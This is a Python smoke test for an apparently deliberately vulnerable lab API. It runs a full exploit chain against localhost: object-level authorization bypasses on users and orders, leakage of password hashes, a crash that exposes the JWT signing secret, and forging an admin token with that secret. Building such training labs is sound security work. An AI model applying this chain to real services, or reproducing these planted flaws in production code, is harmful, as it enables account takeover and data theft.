"""Automated smoke test for the three planted vulnerabilities.

Run this after any code change to confirm all three are still exploitable
exactly as documented in VULNERABILITIES.md. Requires the API to be running
and freshly seeded (`make reset`) at BASE below.

    python scripts/verify_vulns.py

Needs `httpx` and `python-jose` installed (already in requirements.txt).
"""
import json
import sys
import time

import httpx
from jose import jwt

BASE = "http://127.0.0.1:8000"


def main():
    client = httpx.Client(base_url=BASE, timeout=5)

    print("--- docs disabled? ---")
    docs_status = client.get("/docs").status_code
    openapi_status = client.get("/openapi.json").status_code
    print("GET /docs ->", docs_status)
    print("GET /openapi.json ->", openapi_status)
    assert docs_status == 404 and openapi_status == 404

    print("\n--- register attacker ---")
    r = client.post(
        "/auth/register",
        json={"email": "attacker@evil.com", "password": "pw12345", "name": "Attacker"},
    )
    r.raise_for_status()
    attacker_token = r.json()["access_token"]
    attacker_id = client.get(
        "/users/me", headers={"Authorization": f"Bearer {attacker_token}"}
    ).json()["id"]
    print("attacker's real (low-privilege) user id:", attacker_id)

    print("\n--- VULN 1a: BOLA on /users/{id} (attacker reads victim id=1) ---")
    r = client.get("/users/1", headers={"Authorization": f"Bearer {attacker_token}"})
    assert r.status_code == 200
    assert r.json()["email"] == "victim@example.com"
    assert "password_hash" in r.json()  # also VULN 3: excessive data exposure
    print("CONFIRMED")

    print("\n--- VULN 1b: BOLA on /orders/{id} (attacker reads victim's order) ---")
    r = client.get("/orders/1", headers={"Authorization": f"Bearer {attacker_token}"})
    assert r.status_code == 200
    assert "internal_notes" in r.json()["account"]  # nested billing leak
    print("CONFIRMED")

    print("\n--- VULN 2a: trigger the crash + secret leak ---")
    r = client.get(
        "/accounts/1/summary",
        params={"discount": "not-a-number"},
        headers={"Authorization": f"Bearer {attacker_token}"},
    )
    assert r.status_code == 500
    leaked_secret = r.json()["debug"]["jwt_secret_key"]
    print("LEAKED SECRET:", leaked_secret)

    print("\n--- VULN 2b: forge an admin claim for the SAME attacker account ---")
    forged = jwt.encode(
        {
            "sub": str(attacker_id),
            "email": "attacker@evil.com",
            "role": "admin",
            "exp": int(time.time()) + 3600,
        },
        leaked_secret,
        algorithm="HS256",
    )
    r = client.get("/admin/accounts", headers={"Authorization": f"Bearer {forged}"})
    assert r.status_code == 200
    print(f"CONFIRMED: forged admin token retrieved {len(r.json())} accounts")

    print("\n--- sanity: attacker's own (non-forged) token is rejected ---")
    r = client.get("/admin/accounts", headers={"Authorization": f"Bearer {attacker_token}"})
    assert r.status_code == 403

    print("\nALL VULNERABILITIES CONFIRMED WORKING AS DESIGNED.")


if __name__ == "__main__":
    try:
        main()
    except httpx.ConnectError:
        print(f"Could not connect to {BASE}. Is the API running? (make up / make reset)")
        sys.exit(1)
